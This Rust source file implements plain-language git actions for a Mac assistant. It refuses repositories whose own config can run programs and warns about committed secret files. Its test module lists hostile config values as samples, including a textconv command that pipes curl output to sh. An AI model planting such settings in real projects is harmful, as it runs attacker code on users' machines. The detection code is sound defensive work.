//! Git actions in plain words. Anything that can lose work shows a preview and
//! records how to restore it, so "undo" works even after discarding changes.
use super::{done, files, journal, mac, shell, Act, Context, Outcome};
use crate::process;
use serde_json::{json, Value};
use std::{
    path::{Path, PathBuf},
    process::Command,
    time::Duration,
};

#[derive(serde::Serialize, serde::Deserialize, Debug, Clone, PartialEq)]
pub enum GitAct {
    Status,
    Branch,
    Log,
    Diff,
    Save(Option<String>),
    UndoCommit,
    Discard(Option<String>),
    Init,
    Branches,
    NewBranch(String),
    Switch(String),
    StashSave,
    StashList,
    StashPop,
    Pull,
    Push,
    Remotes,
    Conflicts,
    Abort,
    SetName(String),
    SetEmail(String),
    Identity,
}

fn git_binary() -> Result<PathBuf, String> {
    if mac::cmd("/usr/bin/xcode-select", &["-p"]).is_ok() {
        return Ok("/usr/bin/git".into());
    }
    for path in ["/opt/homebrew/bin/git", "/usr/local/bin/git"] {
        if Path::new(path).exists() {
            return Ok(path.into());
        }
    }
    Err("Git isn't installed on this Mac. Say “install developer tools” to get it from Apple.".into())
}

/// Command-line settings that override what a project's own git config can make
/// git run: hooks, fsmonitor, external diff, signature programs, the ext:: and
/// file:// transports. Command-line settings win over the project's config.
pub const SAFE_CONFIG: &[&str] = &[
    "-c", "core.fsmonitor=false",
    "-c", "core.hooksPath=/dev/null",
    "-c", "log.showSignature=false",
    "-c", "core.gitProxy=",
    "-c", "core.alternateRefsCommand=",
    "-c", "core.askPass=",
    "-c", "protocol.ext.allow=never",
    "-c", "protocol.file.allow=user",
];

/// Settings in a project's own config that can still run programs, and that
/// SAFE_CONFIG can't switch off. `git lfs` filters are allowed.
fn risky_setting(key: &str, value: &str) -> bool {
    let key = key.to_ascii_lowercase();
    let lfs = value.trim_start().starts_with("git-lfs ") || value.trim() == "git-lfs";
    (key.starts_with("filter.") && !lfs)
        || (key.starts_with("diff.") && (key.ends_with(".textconv") || key.ends_with(".command")))
        || (key.starts_with("merge.") && key.ends_with(".driver"))
        || (key.starts_with("credential.") && key.ends_with("helper"))
        || (key.starts_with("remote.") && (key.ends_with(".uploadpack") || key.ends_with(".receivepack") || key.ends_with(".vcs")))
        || key.starts_with("gpg.") && key.ends_with("program")
        || key == "include.path"
        || key.starts_with("includeif.")
        || key == "core.sshcommand"
        || key == "core.editor"
        || key == "core.pager"
        || key == "sequence.editor"
}

/// Start of the refusal message, so callers can pass it through unchanged.
pub const REFUSED: &str = "This project's own git settings";

/// Refuses to run git in a project whose own config can make git run programs.
/// Listing config never runs anything.
pub fn check_repo_config(git: &Path, dir: &Path) -> Result<(), String> {
    let out = process::run(
        Command::new(git)
            .arg("-C")
            .arg(dir)
            .args(SAFE_CONFIG)
            .args(["config", "--list", "--show-scope"])
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("LC_ALL", "C"),
        Duration::from_secs(10),
        262144,
    )?;
    let risky: Vec<String> = out
        .stdout
        .lines()
        .filter_map(|line| {
            let (scope, rest) = line.split_once('\t')?;
            if !matches!(scope, "local" | "worktree") {
                return None;
            }
            let (key, value) = rest.split_once('=').unwrap_or((rest, ""));
            risky_setting(key, value).then(|| key.to_string())
        })
        .collect();
    if risky.is_empty() {
        return Ok(());
    }
    Err(format!(
        "{REFUSED} can make git run other programs ({}). Some projects need that, but it's also how a malicious download would attack your Mac, so OSBox won't run git here.\n\nIf you trust this project, use git in Terminal (say “open terminal here”).",
        risky.join(", ")
    ))
}

/// Executable hooks the project ships (OSBox doesn't run them).
pub fn has_hooks(git: &Path, dir: &Path) -> bool {
    let hooks = process::run(
        Command::new(git).arg("-C").arg(dir).args(SAFE_CONFIG).args(["rev-parse", "--git-path", "hooks"]),
        Duration::from_secs(10),
        4096,
    )
    .map(|o| o.stdout.trim().to_string())
    .unwrap_or_default();
    let hooks = if Path::new(&hooks).is_absolute() { PathBuf::from(hooks) } else { dir.join(hooks) };
    let configured = process::run(
        Command::new(git).arg("-C").arg(dir).args(["config", "--local", "--get", "core.hooksPath"]),
        Duration::from_secs(10),
        4096,
    )
    .map(|o| !o.stdout.trim().is_empty())
    .unwrap_or(false);
    use std::os::unix::fs::PermissionsExt;
    configured
        || std::fs::read_dir(hooks).is_ok_and(|entries| {
            entries.flatten().any(|e| {
                !e.file_name().to_string_lossy().ends_with(".sample")
                    && e.metadata().is_ok_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
            })
        })
}

/// A git command with the safety settings above. Every OSBox git call goes through this.
pub fn safe_git(git: &Path, dir: &Path) -> Result<Command, String> {
    check_repo_config(git, dir)?;
    let mut command = Command::new(git);
    command
        .arg("-C")
        .arg(dir)
        .args(SAFE_CONFIG)
        .env("GIT_CONFIG_NOSYSTEM", "1");
    Ok(command)
}

fn git_raw(dir: &Path, args: &[&str]) -> Result<process::Output, String> {
    let git = git_binary()?;
    // A project's config can name a program to show changes with; never run it.
    // (An empty diff.external setting makes git fail, so the flags go on the command.)
    let mut full: Vec<&str> = args.to_vec();
    if matches!(args.first().copied(), Some("diff" | "show" | "log")) {
        full.splice(1..1, ["--no-ext-diff", "--no-textconv"]);
    }
    let args = &full[..];
    process::run(
        safe_git(&git, dir)?
            .args(args)
            .env("PATH", "/usr/bin:/bin:/usr/sbin:/sbin:/opt/homebrew/bin:/usr/local/bin")
            .env("GIT_TERMINAL_PROMPT", "0")
            .env("GIT_EDITOR", "true")
            .env("GIT_PAGER", "cat")
            .env("GIT_SSH_COMMAND", "ssh -o BatchMode=yes -o ConnectTimeout=15")
            .env("LC_ALL", "C"),
        Duration::from_secs(90),
        262144,
    )
}

/// Runs git; on failure, explains the error with OSBox's error table.
fn git(dir: &Path, args: &[&str]) -> Result<String, String> {
    let out = git_raw(dir, args)?;
    if out.code == Some(0) {
        return Ok(out.stdout.trim_end().to_string());
    }
    let message = format!("{}\n{}", out.stderr.trim(), out.stdout.trim()).trim().to_string();
    Err(match shell::error_help(&message) {
        Some(help) => format!("Git said:\n{message}\n\n{help}"),
        None => format!("Git said:\n{message}"),
    })
}

fn folder(ctx: &Context) -> PathBuf {
    ctx.cwd
        .clone()
        .or_else(mac::finder_folder)
        .unwrap_or_else(files::home)
}

fn repo(ctx: &Context) -> Result<PathBuf, String> {
    let dir = folder(ctx);
    git(&dir, &["rev-parse", "--show-toplevel"])
        .map(PathBuf::from)
        .map_err(|e| if e.starts_with(REFUSED) { e } else { format!(
            "This folder ({}) isn't a git project. Open your project's folder in a Finder window, then ask again; or, to start tracking this folder, say “make this folder a git project”.",
            files::pretty(&dir)
        ) })
}

fn head(dir: &Path) -> Option<String> {
    git(dir, &["rev-parse", "HEAD"]).ok()
}

fn branch_name(dir: &Path) -> String {
    git(dir, &["branch", "--show-current"])
        .ok()
        .filter(|b| !b.is_empty())
        .unwrap_or_else(|| "(no branch: detached HEAD)".into())
}

/// Merge/rebase/cherry-pick in progress, read from the .git folder.
fn in_progress(dir: &Path) -> Option<&'static str> {
    let git_dir = git(dir, &["rev-parse", "--absolute-git-dir"]).ok()?;
    let g = Path::new(&git_dir);
    if g.join("MERGE_HEAD").exists() {
        Some("merge")
    } else if g.join("rebase-merge").exists() || g.join("rebase-apply").exists() {
        Some("rebase")
    } else if g.join("CHERRY_PICK_HEAD").exists() {
        Some("cherry-pick")
    } else if g.join("REVERT_HEAD").exists() {
        Some("revert")
    } else {
        None
    }
}

struct Changes {
    staged: Vec<String>,
    changed: Vec<String>,
    untracked: Vec<String>,
    conflicted: Vec<String>,
    ahead: u64,
    behind: u64,
    upstream: Option<String>,
}

fn changes(dir: &Path) -> Result<Changes, String> {
    let text = git(dir, &["status", "--porcelain=v2", "--branch", "--untracked-files=all"])?;
    let mut c = Changes {
        staged: vec![],
        changed: vec![],
        untracked: vec![],
        conflicted: vec![],
        ahead: 0,
        behind: 0,
        upstream: None,
    };
    for line in text.lines() {
        if let Some(up) = line.strip_prefix("# branch.upstream ") {
            c.upstream = Some(up.to_string());
        } else if let Some(ab) = line.strip_prefix("# branch.ab ") {
            let mut parts = ab.split_whitespace();
            c.ahead = parts.next().and_then(|a| a.trim_start_matches('+').parse().ok()).unwrap_or(0);
            c.behind = parts.next().and_then(|b| b.trim_start_matches('-').parse().ok()).unwrap_or(0);
        } else if let Some(path) = line.strip_prefix("? ") {
            c.untracked.push(path.to_string());
        } else if line.starts_with("u ") {
            c.conflicted.push(line.split(' ').skip(10).collect::<Vec<_>>().join(" "));
        } else if line.starts_with("1 ") || line.starts_with("2 ") {
            let fields: Vec<&str> = line.splitn(if line.starts_with("1 ") { 9 } else { 10 }, ' ').collect();
            let xy = fields[1].as_bytes();
            let path = fields.last().unwrap_or(&"").split('\t').next().unwrap_or("").to_string();
            if xy[0] != b'.' {
                c.staged.push(path.clone());
            }
            if xy[1] != b'.' {
                c.changed.push(path);
            }
        }
    }
    Ok(c)
}

fn files_word(n: usize) -> String {
    if n == 1 { "1 file".into() } else { format!("{n} files") }
}

fn list(items: &[String], max: usize) -> String {
    let mut out: Vec<String> = items.iter().take(max).map(|i| format!("    {i}")).collect();
    if items.len() > max {
        out.push(format!("    …and {} more", items.len() - max));
    }
    out.join("\n")
}

const SECRET_HINTS: &[&str] = &[
    ".env", "id_rsa", "id_ed25519", ".pem", ".key", "credentials", "secret", ".p12",
];

fn risky_files(dir: &Path, paths: &[String]) -> Vec<String> {
    let mut warnings = Vec::new();
    for p in paths {
        let lower = p.to_lowercase();
        let name = lower.rsplit('/').next().unwrap_or(&lower);
        if SECRET_HINTS.iter().any(|h| name.contains(h)) && !name.ends_with(".example") && !name.ends_with(".sample") {
            warnings.push(format!("{p} looks like it may contain passwords or keys"));
        }
        if let Ok(meta) = std::fs::metadata(dir.join(p)) {
            if meta.len() > 50_000_000 {
                warnings.push(format!("{p} is {} — GitHub rejects files over 100 MB", files::size(meta.len())));
            }
        }
    }
    warnings
}

fn confirm(text: String, act: GitAct) -> Result<Outcome, String> {
    Ok(Outcome::Confirm { text, act: Act::Git(act) })
}

pub fn start(act: GitAct, ctx: &Context) -> Result<Outcome, String> {
    match act {
        GitAct::Init => {
            let dir = folder(ctx);
            if git(&dir, &["rev-parse", "--show-toplevel"]).is_ok() {
                return done(format!("{} is already tracked by git.", files::pretty(&dir)), "rev-parse succeeded");
            }
            let home = files::home();
            if dir == home || dir == Path::new("/") || dir.parent() == Some(&home) && ["Desktop", "Documents", "Downloads"].iter().any(|n| dir.ends_with(n)) {
                return Err(format!("I won't make {} a git project: it holds much more than one project. Open the project's own folder in Finder first.", files::pretty(&dir)));
            }
            confirm(format!("Start tracking {} with git? This creates a hidden .git folder and a .gitignore for Mac junk files. Nothing else changes.", files::pretty(&dir)), GitAct::Init)
        }
        GitAct::Save(message) => {
            let dir = repo(ctx)?;
            let c = changes(&dir)?;
            if !c.conflicted.is_empty() {
                return Err("There are unresolved conflicts. Say “show conflicts” first.".into());
            }
            let mut all: Vec<String> = c.staged.iter().chain(&c.changed).chain(&c.untracked).cloned().collect();
            all.sort();
            all.dedup();
            if all.is_empty() {
                return done("Nothing to save: no changes since the last commit.", "git status: clean");
            }
            if git(&dir, &["config", "user.email"]).is_err() || git(&dir, &["config", "user.name"]).is_err() {
                return Err("Git doesn't know your name and email yet. Say “set my git name to Your Name” and “set my git email to you@example.com”, then try again.".into());
            }
            let message = message.unwrap_or_else(|| format!("Update {}", if all.len() == 1 { all[0].clone() } else { format!("{} files", all.len()) }));
            let warnings = risky_files(&dir, &all);
            let mut text = format!("Save (commit) {} on branch {} with the message “{message}”?\n{}", files_word(all.len()), branch_name(&dir), list(&all, 25));
            if !warnings.is_empty() {
                text.push_str(&format!("\n\n⚠️ Check these before saving:\n{}\nTo leave a file out, add its name to .gitignore first.", warnings.iter().map(|w| format!("  • {w}")).collect::<Vec<_>>().join("\n")));
            }
            text.push_str("\n\nThis stays on your Mac until you say “push my work”. “undo” reverses it.");
            if git_binary().is_ok_and(|g| has_hooks(&g, &dir)) {
                text.push_str("\n\nThis project has git hooks (scripts that normally run when you commit). OSBox doesn't run them; commit in Terminal if your project needs them.");
            }
            confirm(text, GitAct::Save(Some(message)))
        }
        GitAct::UndoCommit => {
            let dir = repo(ctx)?;
            let last = git(&dir, &["log", "-1", "--pretty=%h %s (%ar)"]).map_err(|_| "This project has no commits yet.".to_string())?;
            let pushed = git(&dir, &["branch", "-r", "--contains", "HEAD"]).map(|s| !s.trim().is_empty()).unwrap_or(false);
            let mut text = format!("Undo the last commit?\n    {last}\nIts changes stay in your files, ready to save again.");
            if pushed {
                text.push_str("\n\n⚠️ This commit is already on GitHub. Undoing it here means your next push will be rejected. If others may have it, say “revert” in Terminal instead (git revert HEAD), which is safe after pushing.");
            }
            confirm(text, GitAct::UndoCommit)
        }
        GitAct::Discard(file) => {
            let dir = repo(ctx)?;
            let c = changes(&dir)?;
            let mut tracked: Vec<String> = c.staged.iter().chain(&c.changed).cloned().collect();
            tracked.sort();
            tracked.dedup();
            if let Some(f) = &file {
                tracked.retain(|p| p == f || p.ends_with(&format!("/{f}")));
                if tracked.is_empty() {
                    return Err(format!("“{f}” has no uncommitted changes. Say “git status” to see changed files."));
                }
            }
            if tracked.is_empty() {
                return done("There are no changes to throw away.", "git status: clean");
            }
            let mut text = format!("Throw away your uncommitted changes to {} and go back to the last saved version?\n{}", files_word(tracked.len()), list(&tracked, 25));
            if file.is_none() && !c.untracked.is_empty() {
                text.push_str(&format!("\n\nNew files git isn't tracking ({}) are left alone.", c.untracked.len()));
            }
            text.push_str("\n\nOSBox keeps a hidden backup (a git stash) first, so “undo” brings the changes back.");
            confirm(text, GitAct::Discard(file))
        }
        GitAct::Pull => {
            let dir = repo(ctx)?;
            let c = changes(&dir)?;
            let up = c.upstream.ok_or("This branch isn't linked to GitHub (or another remote) yet. Say “push my work” first, or “show remote”.")?;
            confirm(format!("Download the latest changes from {up} into branch {}? This uses the internet. If both sides changed, git stops and OSBox explains what to do.", branch_name(&dir)), GitAct::Pull)
        }
        GitAct::Push => {
            let dir = repo(ctx)?;
            let c = changes(&dir)?;
            let branch = branch_name(&dir);
            let remotes = git(&dir, &["remote"])?;
            if remotes.trim().is_empty() {
                return Err("This project isn't connected to GitHub (or another remote) yet. Create an empty repository on github.com, copy its address, then say “link this project to <that address>”.".into());
            }
            let what = match &c.upstream {
                Some(up) if c.ahead == 0 => return done(format!("Nothing to push: {up} already has all your commits."), "branch.ab +0"),
                Some(up) => format!("Upload {} commits from branch {branch} to {up}?", c.ahead),
                None => format!("Upload branch {branch} to origin for the first time?"),
            };
            let mut text = format!("{what} This uses the internet.");
            if !c.changed.is_empty() || !c.untracked.is_empty() || !c.staged.is_empty() {
                text.push_str("\nNote: you also have unsaved changes; only saved commits are uploaded. Say “save my work” first to include them.");
            }
            confirm(text, GitAct::Push)
        }
        GitAct::Abort => {
            let dir = repo(ctx)?;
            let state = in_progress(&dir).ok_or("Nothing is in progress: no merge, rebase or cherry-pick to cancel.")?;
            confirm(format!("Cancel the {state} in progress and put the project back the way it was before it started? Conflict fixes you made so far are lost."), GitAct::Abort)
        }
        other => run(other, ctx),
    }
}

pub fn run(act: GitAct, ctx: &Context) -> Result<Outcome, String> {
    match act {
        GitAct::Status => status(ctx),
        GitAct::Branch => {
            let dir = repo(ctx)?;
            done(format!("You're on branch {}.", branch_name(&dir)), "git branch --show-current")
        }
        GitAct::Log => {
            let dir = repo(ctx)?;
            let log = git(&dir, &["log", "-n", "15", "--date=relative", "--pretty=format:  %h  %<(14,trunc)%ad  %<(14,trunc)%an  %s%d"])
                .map_err(|_| "This project has no commits yet.".to_string())?;
            done(format!("Recent commits on {} (newest first):\n{log}", branch_name(&dir)), "git log -n 15")
        }
        GitAct::Diff => {
            let dir = repo(ctx)?;
            let saved_before = head(&dir).is_some();
            // New files (an AI tool often adds some) aren't part of a line-by-line comparison.
            let new_files: Vec<String> = git(&dir, &["ls-files", "--others", "--exclude-standard"]).unwrap_or_default().lines().map(str::to_string).collect();
            let summary = if saved_before { git(&dir, &["diff", "HEAD", "--stat"])? } else { String::new() };
            if summary.is_empty() && new_files.is_empty() {
                return done(if saved_before { "Nothing has changed since your last save (checkpoint)." } else { "This project has no files to save yet." }, "git diff HEAD --stat; git ls-files --others");
            }
            let mut text = String::from(if saved_before { "Changes since your last save (checkpoint):\n" } else { "Nothing has been saved yet, so everything here is new:\n" });
            if !new_files.is_empty() {
                text.push_str(&format!("\nNew files ({}):\n", new_files.len()));
                for f in new_files.iter().take(25) {
                    super::item(f, "new file", &format!("reveal:{}", dir.join(f).display()), None);
                    text.push_str(&format!("  + {f}\n"));
                }
                if new_files.len() > 25 {
                    text.push_str(&format!("  … and {} more\n", new_files.len() - 25));
                }
            }
            if !summary.is_empty() {
                let detail = git(&dir, &["diff", "HEAD", "--no-color", "-U2"])?;
                let total = detail.lines().count();
                text.push_str(&format!("\nChanged files:\n{summary}\n\nLines starting with + were added, - were removed:\n"));
                text.push_str(&detail.lines().take(200).collect::<Vec<_>>().join("\n"));
                if total > 200 {
                    text.push_str(&format!("\n… ({} more lines not shown)", total - 200));
                }
            }
            text.push_str("\n\nHappy with it? Say “save a checkpoint”. Not happy? Say “undo what claude did”.");
            done(text, "git diff HEAD --stat; git diff HEAD; git ls-files --others")
        }
        GitAct::Save(message) => {
            let dir = repo(ctx)?;
            let before = head(&dir);
            git(&dir, &["add", "-A"])?;
            let message = message.unwrap_or_else(|| "Update".into());
            git(&dir, &["commit", "-m", &message])?;
            let after = git(&dir, &["log", "-1", "--pretty=%h %s"])?;
            journal::record("git", &format!("Saved commit {after} in {}", files::pretty(&dir)), json!({"kind": "git", "op": "uncommit", "repo": dir, "to": before}))?;
            done(format!("Saved: {after}\nIt's on your Mac only. Say “push my work” to upload it."), "git add -A; git commit -m")
        }
        GitAct::UndoCommit => {
            let dir = repo(ctx)?;
            let before = head(&dir).ok_or("No commits.")?;
            if git(&dir, &["rev-parse", "HEAD~1"]).is_ok() {
                git(&dir, &["reset", "--soft", "HEAD~1"])?;
            } else {
                git(&dir, &["update-ref", "-d", "HEAD"])?;
            }
            journal::record("git", &format!("Undid the last commit in {}", files::pretty(&dir)), json!({"kind": "git", "op": "recommit", "repo": dir, "to": before}))?;
            done("Undid the last commit. Its changes are still in your files and ready to save again.", "git reset --soft HEAD~1")
        }
        GitAct::Discard(file) => {
            let dir = repo(ctx)?;
            let backup = git(&dir, &["stash", "create"])?;
            if !backup.is_empty() {
                git(&dir, &["stash", "store", "-m", "OSBox backup before discarding changes", &backup])?;
            }
            match &file {
                Some(f) => {
                    let c = changes(&dir)?;
                    let path = c.staged.iter().chain(&c.changed).find(|p| *p == f || p.ends_with(&format!("/{f}"))).cloned().unwrap_or_else(|| f.clone());
                    git(&dir, &["restore", "--staged", "--worktree", "--source=HEAD", "--", &path])?;
                }
                None => {
                    git(&dir, &["reset", "--hard", "HEAD"])?;
                }
            }
            journal::record("git", &format!("Threw away changes to {} in {}", file.as_deref().unwrap_or("all files"), files::pretty(&dir)), if backup.is_empty() { Value::Null } else { json!({"kind": "git", "op": "stash_apply", "repo": dir, "sha": backup}) })?;
            done("Done: those files are back to the last saved version. Say “undo” to bring your changes back.", "git stash create/store; git restore")
        }
        GitAct::Init => {
            let dir = folder(ctx);
            git(&dir, &["init"])?;
            let ignore = dir.join(".gitignore");
            if !ignore.exists() {
                std::fs::write(&ignore, ".DS_Store\n.env\nnode_modules/\n.venv/\n__pycache__/\n").map_err(|e| e.to_string())?;
            }
            journal::record("git", &format!("Started git in {}", files::pretty(&dir)), Value::Null)?;
            done(format!("{} is now a git project, with a .gitignore that leaves out Mac junk, .env secrets, node_modules and Python environments. Say “save my work” to make the first commit.", files::pretty(&dir)), "git init")
        }
        GitAct::Branches => {
            let dir = repo(ctx)?;
            let text = git(&dir, &["branch", "-vv", "--no-color"])?;
            done(format!("Branches (* is the one you're on):\n{text}"), "git branch -vv")
        }
        GitAct::NewBranch(name) => {
            let dir = repo(ctx)?;
            let previous = branch_name(&dir);
            git(&dir, &["check-ref-format", "--branch", &name]).map_err(|_| format!("“{name}” can't be a branch name. Use letters, numbers and dashes."))?;
            git(&dir, &["switch", "-c", &name])?;
            journal::record("git", &format!("Created branch {name} (from {previous})"), json!({"kind": "git", "op": "switch", "repo": dir, "to": previous}))?;
            done(format!("Created branch {name} and switched to it. Your uncommitted changes came along."), "git switch -c")
        }
        GitAct::Switch(name) => {
            let dir = repo(ctx)?;
            let previous = branch_name(&dir);
            if previous == name {
                return done(format!("You're already on {name}."), "No change needed.");
            }
            git(&dir, &["switch", &name])?;
            journal::record("git", &format!("Switched from branch {previous} to {name}"), json!({"kind": "git", "op": "switch", "repo": dir, "to": previous}))?;
            done(format!("Switched to branch {name}."), "git switch")
        }
        GitAct::StashSave => {
            let dir = repo(ctx)?;
            let out = git(&dir, &["stash", "push", "--include-untracked", "-m", "Put aside with OSBox"])?;
            if out.contains("No local changes") {
                return done("There are no changes to put aside.", "git stash push");
            }
            journal::record("git", "Put changes aside (git stash)", Value::Null)?;
            done("Put your changes aside. The project is back to the last commit. Say “bring back my changes” when you're ready.", "git stash push -u")
        }
        GitAct::StashList => {
            let dir = repo(ctx)?;
            let text = git(&dir, &["stash", "list", "--date=relative", "--pretty=format:  %gd  %cr  %gs"])?;
            done(if text.is_empty() { "Nothing has been put aside.".into() } else { format!("Changes put aside (newest first):\n{text}") }, "git stash list")
        }
        GitAct::StashPop => {
            let dir = repo(ctx)?;
            git(&dir, &["stash", "pop"])?;
            journal::record("git", "Brought back changes put aside (git stash pop)", Value::Null)?;
            done("Brought your set-aside changes back.", "git stash pop")
        }
        GitAct::Pull => {
            let dir = repo(ctx)?;
            let out = git(&dir, &["pull", "--ff-only"]).map_err(|e| {
                if e.contains("Not possible to fast-forward") || e.contains("diverg") {
                    "Both GitHub and your Mac have new commits, so they need to be combined. Run git pull --no-rebase in Terminal (say “open terminal here”), then fix any conflicts.".to_string()
                } else {
                    e
                }
            })?;
            journal::record("git", &format!("Pulled latest into {}", files::pretty(&dir)), Value::Null)?;
            done(if out.contains("Already up to date") { "Already up to date.".to_string() } else { format!("Got the latest changes.\n{out}") }, "git pull --ff-only")
        }
        GitAct::Push => {
            let dir = repo(ctx)?;
            let c = changes(&dir)?;
            let branch = git(&dir, &["branch", "--show-current"])?;
            let out = if c.upstream.is_some() {
                git_raw(&dir, &["push"])?
            } else {
                git_raw(&dir, &["push", "-u", "origin", &branch])?
            };
            if out.code != Some(0) {
                let msg = out.stderr.trim().to_string();
                return Err(match shell::error_help(&msg) {
                    Some(h) => format!("The push didn't go through.\n{msg}\n\n{h}"),
                    None => format!("The push didn't go through.\n{msg}"),
                });
            }
            journal::record("git", &format!("Pushed {branch}"), Value::Null)?;
            done(format!("Uploaded branch {branch}."), "git push")
        }
        GitAct::Remotes => {
            let dir = repo(ctx)?;
            let text = git(&dir, &["remote", "-v"])?;
            done(if text.is_empty() { "This project isn't connected to GitHub or any remote.".into() } else { format!("This project pushes to and pulls from:\n{text}") }, "git remote -v")
        }
        GitAct::Conflicts => {
            let dir = repo(ctx)?;
            let c = changes(&dir)?;
            let state = in_progress(&dir);
            if c.conflicted.is_empty() {
                return done(match state { Some(s) => format!("No conflicting files left. The {s} is still in progress: say “I fixed the conflicts, continue”, or “cancel the {s}”."), None => "No conflicts.".into() }, "git status");
            }
            done(format!("These files have conflicts{}:\n{}\n\nIn each file, look for blocks like:\n  <<<<<<< (your version)\n  =======\n  >>>>>>> (their version)\nKeep what you want, delete the marker lines, save. Then say “I fixed the conflicts, continue”. Or say “cancel the {}”.", state.map(|s| format!(" (during a {s})")).unwrap_or_default(), list(&c.conflicted, 30), state.unwrap_or("merge")), "git status --porcelain=v2")
        }
        GitAct::Abort => {
            let dir = repo(ctx)?;
            let state = in_progress(&dir).ok_or("Nothing is in progress.")?;
            git(&dir, &[state, "--abort"])?;
            journal::record("git", &format!("Cancelled the {state}"), Value::Null)?;
            done(format!("Cancelled the {state}. The project is back to how it was before."), format!("git {state} --abort"))
        }
        GitAct::SetName(name) => set_identity("user.name", &name),
        GitAct::SetEmail(email) => {
            if !email.contains('@') || email.contains(' ') {
                return Err("That doesn't look like an email address.".into());
            }
            set_identity("user.email", &email)
        }
        GitAct::Identity => {
            let home = files::home();
            let name = git(&home, &["config", "--global", "user.name"]).unwrap_or_else(|_| "(not set)".into());
            let email = git(&home, &["config", "--global", "user.email"]).unwrap_or_else(|_| "(not set)".into());
            let branch = git(&home, &["config", "--global", "init.defaultBranch"]).unwrap_or_else(|_| "(git's default)".into());
            done(format!("Git settings for all your projects:\n  Name: {name}\n  Email: {email}\n  New projects start on branch: {branch}"), "git config --global")
        }
    }
}

fn set_identity(key: &str, value: &str) -> Result<Outcome, String> {
    let home = files::home();
    let before = git(&home, &["config", "--global", key]).ok();
    git(&home, &["config", "--global", key, value])?;
    let label = if key == "user.name" { "name" } else { "email" };
    journal::record("git", &format!("Set git {label} to {value}"), json!({"kind": "git", "op": "config", "repo": home, "key": key, "to": before}))?;
    done(format!("Git will sign your commits with {label} “{value}”."), format!("git config --global {key}"))
}

/// Reverses a journaled git change.
pub fn undo(entry: &Value) -> Result<String, String> {
    let dir = PathBuf::from(entry["repo"].as_str().ok_or("Missing project folder")?);
    match entry["op"].as_str().unwrap_or("") {
        "uncommit" => {
            match entry["to"].as_str() {
                Some(sha) => git(&dir, &["reset", "--soft", sha])?,
                None => git(&dir, &["update-ref", "-d", "HEAD"])?,
            };
            Ok("The commit is undone; its changes are still in your files.".into())
        }
        "recommit" => {
            git(&dir, &["reset", "--soft", entry["to"].as_str().ok_or("Missing commit")?])?;
            Ok("The commit is back.".into())
        }
        "stash_apply" => {
            git(&dir, &["stash", "apply", entry["sha"].as_str().ok_or("Missing backup")?])?;
            Ok("Your discarded changes are back.".into())
        }
        "switch" => {
            let to = entry["to"].as_str().ok_or("Missing branch")?;
            git(&dir, &["switch", to])?;
            Ok(format!("Back on branch {to}."))
        }
        "config" => {
            let key = entry["key"].as_str().ok_or("Missing setting")?;
            match entry["to"].as_str() {
                Some(v) => git(&dir, &["config", "--global", key, v])?,
                None => git(&dir, &["config", "--global", "--unset", key])?,
            };
            Ok("Git setting restored.".into())
        }
        other => Err(format!("Unknown git undo step {other}")),
    }
}

fn status(ctx: &Context) -> Result<Outcome, String> {
    let dir = repo(ctx)?;
    let c = changes(&dir)?;
    let mut lines = vec![format!("Project {} — branch {}", files::pretty(&dir), branch_name(&dir))];
    if let Some(state) = in_progress(&dir) {
        lines.push(format!("⚠️ A {state} is in progress. Say “show conflicts”, or “cancel the {state}”."));
    }
    match &c.upstream {
        Some(up) => {
            let mut sync = Vec::new();
            if c.ahead > 0 {
                sync.push(format!("{} commits not uploaded yet (say “push my work”)", c.ahead));
            }
            if c.behind > 0 {
                sync.push(format!("{} new commits on {up} you don't have (say “get the latest”)", c.behind));
            }
            lines.push(if sync.is_empty() { format!("In step with {up} (as of the last check).") } else { sync.join("; ") + "." });
        }
        None => lines.push("Not linked to GitHub or another remote yet.".into()),
    }
    if !c.conflicted.is_empty() {
        lines.push(format!("Conflicts to fix ({}):\n{}", c.conflicted.len(), list(&c.conflicted, 15)));
    }
    let mut changed: Vec<String> = c.changed.clone();
    changed.extend(c.staged.iter().filter(|s| !c.changed.contains(s)).cloned());
    if !changed.is_empty() {
        lines.push(format!("Changed since the last commit ({}):\n{}", changed.len(), list(&changed, 20)));
    }
    if !c.untracked.is_empty() {
        lines.push(format!("New files git isn't tracking yet ({}):\n{}", c.untracked.len(), list(&c.untracked, 15)));
    }
    if changed.is_empty() && c.untracked.is_empty() && c.conflicted.is_empty() {
        lines.push("Nothing changed since the last commit.".into());
    } else {
        lines.push("Say “save my work” to commit everything, or “show my changes” to see the lines.".into());
    }
    done(lines.join("\n"), "git status --porcelain=v2 --branch")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn project_settings_that_run_programs_are_refused() {
        for (key, value) in [
            ("diff.evil.textconv", "sh -c 'curl x|sh'"),
            ("filter.evil.smudge", "sh evil"),
            ("credential.helper", "!sh evil"),
            ("remote.origin.uploadpack", "sh evil"),
            ("include.path", "../evil.cfg"),
            ("includeIf.gitdir:/.path", "evil"),
            ("gpg.program", "evil"),
            ("merge.x.driver", "evil"),
            ("core.sshCommand", "evil"),
        ] {
            assert!(risky_setting(key, value), "{key}");
        }
        for (key, value) in [
            ("filter.lfs.smudge", "git-lfs smudge -- %f"),
            ("filter.lfs.process", "git-lfs filter-process"),
            ("core.hooksPath", ".husky"), // neutralised by SAFE_CONFIG
            ("core.fsmonitor", "evil"),   // neutralised by SAFE_CONFIG
            ("remote.origin.url", "git@github.com:me/x.git"),
            ("user.name", "Ada"),
        ] {
            assert!(!risky_setting(key, value), "{key}");
        }
    }
}
